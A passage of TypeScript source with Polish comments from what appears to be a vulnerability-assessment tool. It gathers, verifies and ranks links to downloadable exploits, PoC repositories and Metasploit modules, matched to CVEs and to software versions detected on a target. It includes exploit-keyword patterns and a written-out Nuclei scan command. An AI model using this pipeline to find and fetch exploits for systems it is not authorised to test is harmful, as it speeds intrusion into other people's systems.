    const edbDdgPromise = jinaText(`https://html.duckduckgo.com/html/?q=${encodeURIComponent(`site:exploit-db.com/exploits "${id}"`)}`, 4500).catch(() => null);
    const ghDdgPromise = jinaText(`https://html.duckduckgo.com/html/?q=${encodeURIComponent(`site:github.com "${id}" exploit`)}`, 4500).catch(() => null);
    const msfDdgPromise = jinaText(`https://html.duckduckgo.com/html/?q=${encodeURIComponent(`site:rapid7.com/db/modules "${id}"`)}`, 4500).catch(() => null);
    const psDdgPromise = jinaText(`https://html.duckduckgo.com/html/?q=${encodeURIComponent(`site:packetstormsecurity.com/files "${id}"`)}`, 4500).catch(() => null);
    const sploitusPromise = jinaText(`https://sploitus.com/?query=${encodeURIComponent(id)}`, 5000).catch(() => null);
    const cveYear = id.split("-")[1];
    const [advResp, repoResp, osvResp, msfPaths, pocGhJson, trickestMd] = await Promise.all([
      getJson(`https://api.github.com/advisories?cve_id=${encodeURIComponent(id)}`, { headers: ghHeaders }).catch(() => null),
      idx < 3 ? getJson(`https://api.github.com/search/repositories?q=${encodeURIComponent(id + " exploit")}&per_page=10&sort=stars&order=desc`, { headers: ghHeaders }).catch(() => null) : Promise.resolve(null),
      getJson(`https://api.osv.dev/v1/vulns/${encodeURIComponent(id)}`).catch(() => null),
      msfModulePaths().catch(() => [] as string[]),
      getJson(`https://raw.githubusercontent.com/nomi-sec/PoC-in-GitHub/master/${cveYear}/${id}.json`).catch(() => null),
      getText(`https://raw.githubusercontent.com/trickest/cve/main/${cveYear}/${id}.md`, 10_000).catch(() => null),
    ]);
    const adv = Array.isArray(advResp) ? advResp[0] : null;
    if (adv?.html_url) push({ source: "GitHub Advisory", label: adv.ghsa_id || "GHSA advisory", url: adv.html_url, note: adv.severity ? `severity: ${adv.severity}` : undefined });
    for (const r of adv?.references || []) if (isDirectExploitRef(r)) { let host = r; try { host = new URL(r).hostname.replace(/^www\./, ""); } catch {} push({ source: "GHSA refs", label: host, url: r, versionMatch: exploitVersionMatch(facts, r) }); }
    {
      // PoC-in-GitHub (nomi-sec): publiczny, weryfikowalny katalog repozytoriów PoC per CVE (JSON w repo, CORS OK).
      // Bierzemy najwyżej oceniane gwiazdkami repozytoria; dla pierwszego szukamy bezpośredniego pliku PoC przez API GitHub.
      if (Array.isArray(pocGhJson)) {
        const repos = (pocGhJson as any[])
          .filter((r: any) => r?.full_name && /^[\w.-]+\/[\w.-]+$/.test(String(r.full_name)))
          .sort((a: any, b: any) => Number(b.stargazers_count || 0) - Number(a.stargazers_count || 0));
        let addedPoc = 0;
        for (const r of repos) {
          if (addedPoc >= 3) break;
          const desc = `${r.full_name || ""} ${r.description || ""}`;
          const stars = Number(r.stargazers_count || 0);
          const pushed = String(r.pushed_at || r.updated_at || r.created_at || "").slice(0, 10);
          let url = `https://github.com/${r.full_name}`;
          let note = `★ ${stars}${pushed ? ` · akt. ${pushed}` : ""} · katalog nomi-sec/PoC-in-GitHub`;
          if (addedPoc === 0) {
            const contents = await getJson(`https://api.github.com/repos/${r.full_name}/contents/`, { headers: ghHeaders }).catch(() => null);
            const pocFile = (Array.isArray(contents) ? contents : []).find((x: any) => x?.type === "file" && x?.html_url && /(poc|exploit|payload|shellcode|rce|inject|bypass|shell|cve)/i.test(x.name || "") && !/readme|licen[cs]e/i.test(x.name || ""));
            if (pocFile?.html_url) { url = pocFile.html_url; note += ` · plik: ${pocFile.name}`; }
          }
          push({ source: "PoC-in-GitHub", label: r.full_name, url, note, versionMatch: exploitVersionMatch(facts, desc) });
          addedPoc++;
        }
      }
      // trickest/cve: społecznościowa lista PoC per CVE (plik Markdown w repo). Filtrujemy do repozytoriów, których
      // nazwa wskazuje na PoC/exploit/CVE (pomijamy wiki, listy awesome i agregatory), maks. 3 unikalne repozytoria.
      if (typeof trickestMd === "string" && trickestMd.length > 40) {
        const idLow = id.toLowerCase();
        const idSlug = idLow.replace(/-/g, "_");
        const ghLinks = [...trickestMd.matchAll(/https:\/\/github\.com\/([\w.-]+)\/([\w.-]+)/g)].map(m => ({ owner: m[1], repo: m[2] }));
        const trScore = (owner: string, repo: string) => {
          const t = `${owner}/${repo}`.toLowerCase();
          let s = /(poc|exploit|payload|rce|vuln|cve)/.test(t) ? 10 : 0;
          if (t.includes(idLow) || t.includes(idSlug) || t.includes(idLow.replace(/-/g, ""))) s += 8;
          if (/(awesome|wiki|top$|checker|scores|intelligence|nuclei-templates|\/kev$|dashboard|case.?study|writeup)/.test(t)) s -= 12;
          return s;
        };
        const seenTr = new Set<string>();
        for (const gl of ghLinks.sort((a, b) => trScore(b.owner, b.repo) - trScore(a.owner, a.repo))) {
          if (seenTr.size >= 3) break;
          const repo = `${gl.owner}/${gl.repo}`;
          if (seenTr.has(repo) || /^(rapid7|projectdiscovery|nomi-sec|trickest)$/i.test(gl.owner)) continue;
          if (trScore(gl.owner, gl.repo) < 8) continue;
          seenTr.add(repo);
          push({ source: "trickest/cve", label: repo, url: `https://github.com/${repo}`, note: "z listy PoC trickest/cve (repozytorium PoC dla tego CVE — sprawdź README i plik exploita)", versionMatch: exploitVersionMatch(facts, repo) });
        }
      }
    }
    {
      // Packet Storm (DDG): pliki z kodem exploita dla konkretnego CVE — tylko bezpośrednie adresy /files/<id>/.
      if (![...byUrl.values()].some(l => l.source.startsWith("Packet Storm"))) {
        const psCveText = await psDdgPromise;
        if (psCveText) {
          const seenPs = new Set<string>();
          for (const m of psCveText.matchAll(/\[([^\]]{3,140})\]\(https:\/\/duckduckgo\.com\/l\/\?uddg=([^&)\s]+)[^)]*\)/g)) {
            let decoded = ""; try { decoded = decodeURIComponent(m[2]); } catch { continue; }
            const mm = decoded.match(/https:\/\/(?:packetstormsecurity\.com|packetstorm\.news)\/files\/(\d+)\/([^?#\s]*)/);
            if (!mm || seenPs.has(mm[1])) continue;
            seenPs.add(mm[1]);
            const title = (m[1] || "").trim();
            push({ source: "Packet Storm", label: title.slice(0, 90) || `Packet Storm #${mm[1]}`, url: `https://packetstormsecurity.com/files/${mm[1]}/${mm[2] || ""}`, note: `plik #${mm[1]} (via DDG) · ${id}`, versionMatch: exploitVersionMatch(facts, title) });
            if (seenPs.size >= 3) break;
          }
        }
      }
      // Sploitus (agregator): wpisy exploitów/PoC zaindeksowane dla tego CVE — jako dodatkowe, oznaczone źródło.
      const sploitusText = await sploitusPromise;
      if (typeof sploitusText === "string") {
        const re = /\[([^\]]{6,240})\]\((https:\/\/sploitus\.com\/exploit\?id=[^)\s]+)\)/g;
        const seenSp = new Set<string>();
        const cands = [...sploitusText.matchAll(re)]
          .map(m => ({ title: m[1].replace(/\s+/g, " ").trim(), url: m[2] }))
          .filter(c => !/at NVD|Authoritative description/i.test(c.title))
          .map(c => ({ ...c, sc: (/(poc|proof[- ]of[- ]concept|exploit|rce|payload|shell|inject|bypass|deserial|upload|traversal|sqli|xss|ssrf|jndi|log4shell)/i.test(c.title) ? 5 : 0) + (/\b(edb|exploit-db|github|packetstorm|metasploit|rapid7|nuclei|vulners|kitploit)\b/i.test(c.title) ? 2 : 0) + (/unofficial|research|analysis|writeup|cve-\d{4}/i.test(c.title) ? 1 : 0) }))
          .sort((a, b) => b.sc - a.sc);
        for (const c of cands) {
          if (seenSp.size >= 3 || c.sc < 5) break;
          if (seenSp.has(c.url) || byUrl.has(c.url.replace(/^https?:\/\//i, "").replace(/^www\./i, "").toLowerCase())) continue;
          seenSp.add(c.url);
          push({ source: "Sploitus (wpis)", label: c.title.slice(0, 90), url: c.url, note: "wpis agregatora Sploitus — otwórz, aby zobaczyć źródło i payload", versionMatch: exploitVersionMatch(facts, c.title) });
        }
      }
    }
    {
      let pushedRepos = 0;
      const idPartLow = id.slice(4).toLowerCase(); const slugLow = id.toLowerCase().replace(/-/g, "_");
      for (const item of (repoResp?.items || []).slice(0, 10)) {
        if (!item?.html_url || pushedRepos >= 3 || item.archived || !item.size) continue;
        const text = `${item.full_name || ""} ${item.description || ""} ${(item.topics || []).join(" ")}`;
        const lt = text.toLowerCase();
        const cveHit = lt.includes(id.toLowerCase()) || lt.includes(idPartLow) || lt.includes(slugLow);
        const versionHit = exploitVersionMatch(facts, text);
        if (!cveHit && !versionHit) continue;
        let linkUrl = item.html_url; let linkNote = `★ ${item.stargazers_count ?? 0}`;
        if (pushedRepos === 0 && item.full_name) {
          const contents = await getJson(`https://api.github.com/repos/${item.full_name}/contents/`, { headers: ghHeaders }).catch(() => null);
          const pocFile = (Array.isArray(contents) ? contents : []).find((x: any) => x?.type === "file" && x?.html_url && new RegExp(`poc|exploit|payload|${idPartLow}|${slugLow}`, "i").test(x.name || ""));
          if (pocFile?.html_url) { linkUrl = pocFile.html_url; linkNote = `★ ${item.stargazers_count ?? 0} · plik PoC: ${pocFile.name}`; }
        }
        push({ source: "GitHub PoC", label: item.full_name || item.html_url, url: linkUrl, note: `${linkNote}${cveHit ? "" : " · bez CVE w nazwie/opisie — sprawdź ręcznie"}`, versionMatch: versionHit });
        pushedRepos++;
      }
    }
    if (![...byUrl.values()].some(l => l.source.startsWith("GitHub PoC"))) {
      const ghDdgText = await ghDdgPromise;
      if (ghDdgText) {
        const seenGh = new Set<string>();
        for (const m of ghDdgText.matchAll(/\[([^\]]{3,140})\]\(https:\/\/duckduckgo\.com\/l\/\?uddg=([^&)\s]+)[^)]*\)/g)) {
          let decoded = ""; try { decoded = decodeURIComponent(m[2]); } catch { continue; }
          const mm = decoded.match(/https:\/\/github\.com\/([^/]+)\/([^/]+)\/blob\/[^/]+\/(.+)$/);
          if (!mm) continue;
          const file = (mm[3].split("/").pop() || "").toLowerCase();
          const slugRe = new RegExp(`${id.slice(4)}|${id.toLowerCase().replace(/-/g, "_")}`, "i");
          if (!/(poc|exploit|payload|shellcode|rce|inject|bypass|shell)/.test(file) && !slugRe.test(decoded)) continue;
          const win = ghDdgText.slice(m.index || 0, (m.index || 0) + 500);
          if (!win.includes(id) && !slugRe.test(decoded)) continue;
          const direct = `https://github.com/${mm[1]}/${mm[2]}/blob/${decoded.split("/blob/")[1]}`;
          if (seenGh.has(direct)) continue;
          seenGh.add(direct);
          push({ source: "GitHub PoC (DDG)", label: `${mm[1]}/${mm[2]}/${mm[3].split("/").pop()}`, url: direct, note: "plik PoC z wyszukiwarki (DDG)", versionMatch: exploitVersionMatch(facts, `${m[1]} ${decoded}`) });
          if (seenGh.size >= 3) break;
        }
      }
    }
    for (const ref of osvResp?.references || []) {
      const url = ref?.url; if (!url) continue;
      const type = String(ref.type || "").toUpperCase();
      if (type !== "EXPLOIT" && !isDirectExploitRef(url)) continue;
      let host = url; try { host = new URL(url).hostname.replace(/^www\./, ""); } catch {}
      push({ source: type === "EXPLOIT" ? "OSV EXPLOIT" : "OSV refs", label: host, url, versionMatch: exploitVersionMatch(facts, url) });
    }
    for (const alias of osvResp?.aliases || []) if (/^GHSA-[A-Z0-9]+$/i.test(String(alias))) push({ source: "OSV/GHSA", label: String(alias), url: `https://github.com/advisories/${alias}` });
    const edbText = [...byUrl.values()].some(l => l.url.includes("exploit-db.com/exploits/")) ? null : await jinaText(`https://www.exploit-db.com/search?cve=${encodeURIComponent(id)}`, 4500).catch(() => null);
    if (edbText) {
      const seen = new Set<string>();
      for (const m of edbText.matchAll(/\[([^\]]{3,120})\]\((?:https:\/\/www\.exploit-db\.com)?(\/exploits\/(\d+)[^)\s]*)\)/g)) {
        if (seen.has(m[3]) || byUrl.size > 12) continue; seen.add(m[3]);
        push({ source: /metasploit/i.test(m[1]) ? "Exploit-DB (MSF)" : "Exploit-DB", label: m[1].trim().slice(0, 90), url: `https://www.exploit-db.com${m[2]}`, note: `EDB-ID ${m[3]}`, versionMatch: exploitVersionMatch(facts, m[1]) });
      }
    }
    const edbDdgText = [...byUrl.values()].some(l => l.source.startsWith("Exploit-DB")) ? null : await edbDdgPromise;
    if (edbDdgText) {
      const seenDdg = new Set<string>();
      for (const m of edbDdgText.matchAll(/\[([^\]]{3,140})\]\(https:\/\/duckduckgo\.com\/l\/\?uddg=([^&)\s]+)[^)]*\)/g)) {
        let decoded = ""; try { decoded = decodeURIComponent(m[2]); } catch { continue; }
        const mm = decoded.match(/https:\/\/www\.exploit-db\.com\/exploits\/(\d+)/);
        if (!mm || seenDdg.has(mm[1])) continue;
        seenDdg.add(mm[1]);
        push({ source: /metasploit/i.test(m[1]) ? "Exploit-DB (MSF)" : "Exploit-DB", label: m[1].trim().slice(0, 90), url: `https://www.exploit-db.com/exploits/${mm[1]}`, note: `EDB-ID ${mm[1]} (via DDG)`, versionMatch: exploitVersionMatch(facts, m[1]) });
        if (seenDdg.size >= 4) break;
      }
    }
    const msfText = [...byUrl.values()].some(l => l.source.startsWith("Metasploit")) ? null : await msfDdgPromise;
    if (msfText) {
      const seen = new Set<string>();
      for (const m of msfText.matchAll(/\[([^\]]{3,140})\]\(https:\/\/duckduckgo\.com\/l\/\?uddg=([^&)\s]+)[^)]*\)/g)) {
        let decoded = ""; try { decoded = decodeURIComponent(m[2]); } catch { continue; }
        const mm = decoded.match(/https:\/\/www\.rapid7\.com(\/db\/modules\/(?:exploit|auxiliary)\/[^\s"'&]+)/);
        if (!mm) continue;
        const direct = `https://www.rapid7.com${mm[1]}`;
        if (seen.has(direct)) continue;
        const win = msfText.slice(m.index || 0, (m.index || 0) + 500);
        if (!win.includes(id) && !direct.toLowerCase().includes(id.toLowerCase().replace(/-/g, "_"))) continue;
        seen.add(direct);
        const modPath = mm[1].replace("/db/modules/", "");
        push({ source: "Metasploit (Rapid7 DB)", label: (m[1] || "").trim().slice(0, 70) || modPath, url: direct, note: modPath, versionMatch: exploitVersionMatch(facts, `${m[1]} ${direct}`) });
        if (byUrl.size > 12) break;
      }
    }
    if (msfPaths?.length) {
      const stopWords = new Set(["remote", "code", "execution", "vulnerability", "vulnerabilities", "attacker", "allows", "affected", "versions", "version", "through", "discovered", "unspecified", "multiple", "products", "product", "server", "service", "application", "software", "system", "windows", "linux", "could", "before", "after", "which", "that", "this"]);
      const tokens = uniq(`${cve.title || ""} ${(cve.description || "").slice(0, 800)} ${adv?.summary || ""} ${(adv?.description || "").slice(0, 800)} ${(facts.technologies || []).map(t => t.name).join(" ")} ${[...byUrl.values()].map(l => l.label).join(" ")}`.toLowerCase().split(/[^a-z0-9_]+/).filter(w => w.length >= 5 && !stopWords.has(w)).flatMap(w => [w, w.replace(/\d+$/, "")]).filter(w => w.length >= 5));
      const cveSlug = id.toLowerCase().replace(/-/g, "_");
      const idPart = id.slice(4);
      const idNum = id.split("-").pop() || "";
      const productTokens = uniq([...(facts.cpes || []).flatMap(cpe => { const parsed = parseCpe(cpe); return parsed ? [parsed.product, parsed.vendor] : []; }), ...(facts.technologies || []).map(t => t.name)].map(x => x.toLowerCase().replace(/[^a-z0-9_]+/g, "")).filter(w => w.length >= 4));
      const scorePath = (path: string) => { const lp = path.toLowerCase(); let sc = (lp.includes(cveSlug) ? 100 : 0) + (path.startsWith("modules/exploits/") ? 5 : 0); for (const t of tokens) if (lp.includes(t)) sc += 10; for (const t of productTokens) if (lp.includes(t)) sc += 15; if (idNum.length >= 4 && lp.includes(idNum)) sc += 3; return sc; };
      const checkedPaths = new Set<string>();
      const pushMsfModule = (path: string, viaTitle = false) => {
        push({ source: "Metasploit (GitHub)", label: path.split("/").pop()?.replace(/\.rb$/, "") || path, url: `https://github.com/rapid7/metasploit-framework/blob/master/${path}`, note: path.startsWith("modules/auxiliary/") ? `moduł pomocniczy MSF: ${path} — CVE potwierdzone w pliku (master; brak w lokalnej konsoli = aktualizacja frameworka)` : viaTitle ? `moduł MSF dopasowany po znalezionym PoC: ${path} — CVE potwierdzone w pliku (master; brak w lokalnej konsoli = aktualizacja frameworka)` : `moduł MSF: ${path} — CVE potwierdzone w pliku (master; brak w lokalnej konsoli = aktualizacja frameworka)`, versionMatch: exploitVersionMatch(facts, path) });
      };
      const verifyMsfCandidates = async (cands: string[], viaTitle = false) => {
        await mapLimit(cands, 4, async path => {
          checkedPaths.add(path);
          const rawContent = await getText(`https://raw.githubusercontent.com/rapid7/metasploit-framework/master/${path}`).catch(() => null);
          let confirmed = !!rawContent && (rawContent.includes(id) || rawContent.includes(idPart) || rawContent.toLowerCase().includes(cveSlug));
          if (!confirmed) {
            const docPath = path.replace(/^modules\/exploits\//, "documentation/modules/exploit/").replace(/^modules\/auxiliary\//, "documentation/modules/auxiliary/").replace(/\.rb$/, ".md");
            if (docPath !== path) { const docContent = await getText(`https://raw.githubusercontent.com/rapid7/metasploit-framework/master/${docPath}`).catch(() => null); confirmed = !!docContent && (docContent.includes(id) || docContent.includes(idPart) || docContent.toLowerCase().includes(cveSlug)); }
          }
          if (confirmed) pushMsfModule(path, viaTitle);
          return null;
        });
      };
      const slugCands = msfPaths.filter(path => { const lp = path.toLowerCase(); return lp.includes(cveSlug) || (idNum.length >= 4 && lp.includes(idNum)); });
      const candidates = uniq([...slugCands, ...msfPaths.filter(path => scorePath(path) > 0).sort((a, b) => scorePath(b) - scorePath(a)).slice(0, 8)]).slice(0, 10);
      await verifyMsfCandidates(candidates);
      if (![...byUrl.values()].some(l => l.source.startsWith("Metasploit"))) {
        const extraTokens = uniq([...byUrl.values()].flatMap(l => l.label.toLowerCase().split(/[^a-z0-9_]+/)).filter(w => w.length >= 4 && !stopWords.has(w)));
        const score2 = (path: string) => { const lp = path.toLowerCase(); let sc = path.startsWith("modules/exploits/") ? 5 : 0; for (const t of extraTokens) if (lp.includes(t)) sc += 10; for (const t of productTokens) if (lp.includes(t)) sc += 15; return sc; };
        const cands2 = msfPaths.filter(path => !checkedPaths.has(path) && score2(path) >= 15).sort((a, b) => score2(b) - score2(a)).slice(0, 6);
        if (cands2.length) await verifyMsfCandidates(cands2, true);
      }
      if (![...byUrl.values()].some(l => l.source.startsWith("Metasploit"))) {
        const distinctiveTokens = tokens.filter(t => !["apache", "microsoft", "oracle", "ibm", "cisco", "linux", "windows", "server", "http", "https"].includes(t));
        const nameCandidates = distinctiveTokens.length ? msfPaths.filter(path => !checkedPaths.has(path) && distinctiveTokens.some(t => path.toLowerCase().includes(t))).sort((a, b) => scorePath(b) - scorePath(a)).slice(0, 3) : [];
        for (const path of nameCandidates) push({ source: "Metasploit (kandydat po nazwie)", label: path.split("/").pop()?.replace(/\.rb$/, "") || path, url: `https://github.com/rapid7/metasploit-framework/blob/master/${path}`, note: "kandydat po nazwie pliku — CVE niepotwierdzone w treści modułu; sprawdź opis i wykonaj check w msfconsole", versionMatch: exploitVersionMatch(facts, path) });
      }
    }
    {
      // Gotowy szablon detekcji Nuclei dla CVE (bezpośredni plik YAML w repozytorium projektdiscovery/nuclei-templates).
      const year = id.split("-")[1];
      const tplPaths = [`http/cves/${year}/${id}.yaml`, `javascript/cves/${year}/${id}.yaml`];
      const tplFetched = await Promise.all(tplPaths.map(path => getText(`https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/${path}`, 8000).catch(() => null)));
      const tplIdx = tplFetched.findIndex(txt => !!txt && /(^|\n)\s*id:\s*/i.test(txt));
      if (tplIdx >= 0) {
        const path = tplPaths[tplIdx];
        push({ source: "Nuclei (szablon detekcji)", label: `${id}.yaml`, url: `https://github.com/projectdiscovery/nuclei-templates/blob/main/${path}`, note: `szablon Nuclei (${path}) — uruchom: nuclei -u https://<cel> -t ${path} -id ${id} (szablon detekcyjny, nie exploit; bez flag destrukcyjnych)`, versionMatch: exploitVersionMatch(facts, id) });
      }
    }
    const rank = (src: string) => src.startsWith("Exploit-DB") ? 0 : src.startsWith("Metasploit") && !src.includes("kandydat") ? 1 : src.startsWith("OSV EXPLOIT") ? 2 : src.startsWith("Packet Storm") ? 3 : src.startsWith("PoC-in-GitHub") ? 4 : src.startsWith("GitHub PoC") ? 5 : src.startsWith("trickest/cve") ? 6 : src.startsWith("Nuclei") ? 7 : src.startsWith("Sploitus") ? 8 : src.startsWith("Metasploit") ? 9 : src.startsWith("GitHub Advisory") ? 10 : 11;
    const sortedLinks = [...byUrl.values()].sort((a, b) => rank(a.source) - rank(b.source) || Number(b.versionMatch || false) - Number(a.versionMatch || false));
    const seenMod = new Set<string>(); const deduped: ExploitLink[] = [];
    for (const l of sortedLinks) {
      if (l.source.startsWith("Metasploit")) {
        const modKey = `${l.source}|${(l.label.toLowerCase().split("/").pop() || l.url).replace(/\/$/, "")}`;
        if (seenMod.has(modKey)) continue;
        seenMod.add(modKey);
      }
      deduped.push(l);
    }
    return deduped.filter(l => isDownloadableExploitUrl(l.url)
      || (l.source.startsWith("PoC-in-GitHub") || l.source.startsWith("trickest/cve")) && /^https:\/\/github\.com\/[^/\s]+\/[^/\s]+\/?$/.test(l.url)
      || l.source.startsWith("Sploitus") && /^https:\/\/sploitus\.com\/exploit\?id=/.test(l.url)).slice(0, 14);
  };
  facts.exploitPoCs = {};
  await mapLimit(targets, 4, async (cve, idx) => {
    const key = cve.id.toUpperCase();
    const cachedLinks = verifiedExploitCache.get(key);
    if (cachedLinks) { facts.exploitPoCs![key] = cachedLinks.map(l => ({ ...l, versionMatch: exploitVersionMatch(facts, `${l.label} ${l.url}`) })); return null; }
    const collected = await collectForCve(cve, idx).catch(() => []);
    verifiedExploitCache.set(key, collected);
    facts.exploitPoCs![key] = collected;
    return null;
  });
  {
    const targetIds = new Set(targets.map(t => t.id.toUpperCase()));
    const extraTargets = sortedCves.filter(c => !targetIds.has(c.id.toUpperCase())).slice(0, Math.max(0, 12 - targets.length));
    await mapLimit(extraTargets, 4, async cve => {
      const id = cve.id.toUpperCase();
      const osv = await getJson(`https://api.osv.dev/v1/vulns/${encodeURIComponent(id)}`).catch(() => null);
      const links: ExploitLink[] = []; const seen = new Set<string>();
      const pushX = (l: ExploitLink) => { const key = l.url.replace(/^https?:\/\//i, "").replace(/^www\./i, "").replace(/\/$/, "").toLowerCase(); if (/^https?:\/\//i.test(l.url) && !seen.has(key)) { seen.add(key); links.push(l); } };
      for (const ref of osv?.references || []) {
        const url = ref?.url; if (!url) continue;
        const type = String(ref.type || "").toUpperCase();
        if (type !== "EXPLOIT" && !isDirectExploitRef(url)) continue;
        let host = url; try { host = new URL(url).hostname.replace(/^www\./, ""); } catch {}
        pushX({ source: type === "EXPLOIT" ? "OSV EXPLOIT" : "OSV refs", label: host, url, versionMatch: exploitVersionMatch(facts, url) });
      }
      for (const r of cve.refs || []) if (isDirectExploitRef(r)) pushX({ source: "referencje CVE", label: exploitRefLabel(r), url: r });
      const filteredLinks = links.filter(l => isDownloadableExploitUrl(l.url)).slice(0, 10);
      if (filteredLinks.length && !verifiedExploitCache.has(id)) verifiedExploitCache.set(id, filteredLinks);
      facts.exploitPoCs![id] = filteredLinks;
      return null;
    });
  }
}
/** Zweryfikowane exploity/PoC dopasowane do konkretnych wykrytych aplikacji i ich wersji (nie tylko po CVE).
 *  Źródła: GitHub repo-search po nazwie+wersji (z plikiem PoC w repo), Exploit-DB search po nazwie+wersji
 *  (strona + fallback DDG), filtrowane do bezpośrednio pobieralnych stron/plików. Wyniki są cache'owane per "nazwa wersja". */
async function addVersionExploits(facts: Facts): Promise<void> {
  facts.versionExploits = {};
  const techList: Array<{ name: string; version: string }> = [];
  const seenTech = new Set<string>();
  const addTech = (name: string, version: string) => {
    const k = `${name} ${version}`.trim().toLowerCase();
    if (!name || !version || seenTech.has(k)) return;
    seenTech.add(k);
    techList.push({ name, version });
  };
  for (const t of facts.technologies || []) if (t.name && t.version) addTech(t.name, t.version);
  for (const cpe of facts.cpes || []) { const p = parseCpe(cpe); if (p?.version) addTech(p.product.replace(/_/g, " "), p.version); }
  const riskOf = (t: { name: string; version: string }) => {
    const ids = techCveIds(facts, { name: t.name, version: t.version, source: "fingerprint" });
    const kev = ids.filter(id => (facts.cveDetails || []).find(c => c.id.toUpperCase() === id.toUpperCase())?.kev).length;
    const eol = (facts.eolStatus || []).find(e => e.name.toLowerCase() === t.name.toLowerCase() && e.version === t.version);
    const pocCve = ids.reduce((n, id) => n + (facts.exploitPoCs?.[id.toUpperCase()]?.length || 0), 0);
    const wp = (facts.wpChecks || []).some(w => w.outdated && t.name.toLowerCase().includes(w.slug.toLowerCase()));
    return ids.length * 8 + kev * 40 + (eol && !eol.supported ? 35 : 0) + Math.min(20, pocCve * 5) + (wp ? 15 : 0);
  };
  const techs = techList.map(t => ({ t, score: riskOf(t) })).sort((a, b) => b.score - a.score || a.t.name.localeCompare(b.t.name)).map(x => x.t).slice(0, 12);
  if (!techs.length) return;
  const ghHeaders = { accept: "application/vnd.github+json" };
  await mapLimit(techs, 3, async tech => {
    const cacheKey = `${tech.name} ${tech.version}`.toLowerCase();
    const cached = versionExploitCache.get(cacheKey);
    if (cached) { facts.versionExploits![cacheKey] = cached; return null; }
    const q = `${tech.name} ${tech.version}`;
    const nameTokens = tech.name.toLowerCase().split(/[^a-z0-9]+/).filter(w => w.length >= 3);
    const versionLow = tech.version.toLowerCase();
    const byUrl = new Map<string, ExploitLink>();
    const push = (l: ExploitLink) => {
      if (!l.url || !/^https?:\/\//i.test(l.url)) return;
      if (!isDownloadableExploitUrl(l.url) && !(l.source.startsWith("Sploitus") && /^https:\/\/sploitus\.com\/exploit\?id=/.test(l.url))) return;
      const key = l.url.replace(/^https?:\/\//i, "").replace(/^www\./i, "").replace(/\/$/, "").toLowerCase();
      if (!byUrl.has(key)) byUrl.set(key, l);
    };
    const sploitusPromise = jinaText(`https://sploitus.com/?query=${encodeURIComponent(q)}`, 4500).catch(() => null);
    const edbDdgPromise = jinaText(`https://html.duckduckgo.com/html/?q=${encodeURIComponent(`site:exploit-db.com/exploits "${q}"`)}`, 4000).catch(() => null);
    const ghDdgPromise = jinaText(`https://html.duckduckgo.com/html/?q=${encodeURIComponent(`site:github.com "${q}" exploit`)}`, 4000).catch(() => null);
    const psDdgPromise = jinaText(`https://html.duckduckgo.com/html/?q=${encodeURIComponent(`site:packetstormsecurity.com/files "${q}"`)}`, 4000).catch(() => null);
    const r7DdgPromise = jinaText(`https://html.duckduckgo.com/html/?q=${encodeURIComponent(`site:rapid7.com/db/modules "${q}"`)}`, 4000).catch(() => null);
    const r7DirectPromise = jinaText(`https://www.rapid7.com/db/?q=${encodeURIComponent(q)}&type=metasploit`, 4500).catch(() => null);
    const nucleiDdgPromise = jinaText(`https://html.duckduckgo.com/html/?q=${encodeURIComponent(`site:github.com/projectdiscovery/nuclei-templates "${tech.name}"`)}`, 4000).catch(() => null);
    const [repoResp, edbText, edbProductText, msfPaths] = await Promise.all([
      getJson(`https://api.github.com/search/repositories?q=${encodeURIComponent(`"${q}" exploit`)}&per_page=8&sort=stars&order=desc`, { headers: ghHeaders }).catch(() => null),
      jinaText(`https://www.exploit-db.com/search?q=${encodeURIComponent(q)}`, 4500).catch(() => null),
      jinaText(`https://www.exploit-db.com/search?q=${encodeURIComponent(tech.name)}`, 4500).catch(() => null),
      getMsfModulePaths(15_000).catch(() => [] as string[]),
    ]);
    let pushedRepos = 0;
    for (const item of (repoResp?.items || []).slice(0, 8)) {
      if (!item?.html_url || pushedRepos >= 3 || item.archived || !item.size) continue;
      const text = `${item.full_name || ""} ${item.description || ""} ${(item.topics || []).join(" ")}`.toLowerCase();
      const nameHit = nameTokens.some(t => text.includes(t)) || text.includes(tech.name.toLowerCase());
      if (!nameHit || !textHasVersion(text, tech.version)) continue;
      let linkUrl = item.html_url; let linkNote = `★ ${item.stargazers_count ?? 0}`;
      if (pushedRepos === 0 && item.full_name) {
        const contents = await getJson(`https://api.github.com/repos/${item.full_name}/contents/`, { headers: ghHeaders }).catch(() => null);
        const pocFile = (Array.isArray(contents) ? contents : []).find((x: any) => x?.type === "file" && x?.html_url && /(poc|exploit|payload|shellcode|rce|inject|bypass|shell)/i.test(x.name || ""));
        if (pocFile?.html_url) { linkUrl = pocFile.html_url; linkNote = `★ ${item.stargazers_count ?? 0} · plik PoC: ${pocFile.name}`; }
      }
      push({ source: "GitHub PoC (wersja)", label: item.full_name || item.html_url, url: linkUrl, note: `${linkNote} · dopasowanie: ${tech.name} ${tech.version}`, versionMatch: true });
      pushedRepos++;
    }
    const seenEdb = new Set<string>();
    if (edbText) {
      for (const m of edbText.matchAll(/\[([^\]]{3,140})\]\((?:https:\/\/www\.exploit-db\.com)?(\/exploits\/(\d+)[^)\s]*)\)/g)) {
        if (seenEdb.has(m[3]) || byUrl.size >= 12) continue;
        seenEdb.add(m[3]);
        const title = m[1].trim();
        const titleLow = title.toLowerCase();
        const exact = textHasVersion(title, tech.version) && textHasNameToken(title, tech.name);
        push({ source: /metasploit/i.test(title) ? "Exploit-DB (MSF, wersja)" : "Exploit-DB (wersja)", label: title.slice(0, 90), url: `https://www.exploit-db.com/exploits/${m[3]}`, note: `EDB-ID ${m[3]}${exact ? ` · tytuł zawiera ${tech.name} ${tech.version}` : ` · wynik wyszukiwania dla ${tech.name} ${tech.version} — potwierdź wersję w treści`}`, versionMatch: exact });
      }
    }
    if (edbProductText) {
      let addedProduct = 0;
      for (const m of edbProductText.matchAll(/\[([^\]]{3,140})\]\((?:https:\/\/www\.exploit-db\.com)?(\/exploits\/(\d+)[^)\s]*)\)/g)) {
        if (seenEdb.has(m[3]) || byUrl.size >= 12 || addedProduct >= 4) continue;
        const title = m[1].trim();
        const titleLow = title.toLowerCase();
        if (!nameTokens.some(t => titleLow.includes(t)) && !titleLow.includes(tech.name.toLowerCase())) continue;
        seenEdb.add(m[3]);
        const exact = textHasVersion(title, tech.version);
        push({ source: /metasploit/i.test(title) ? "Exploit-DB (MSF, produkt)" : "Exploit-DB (produkt)", label: title.slice(0, 90), url: `https://www.exploit-db.com/exploits/${m[3]}`, note: `EDB-ID ${m[3]} · wynik dla produktu ${tech.name}${exact ? ` (tytuł wspomina ${tech.version})` : ` — sprawdź, czy dotyczy wersji ${tech.version}`}`, versionMatch: exact });
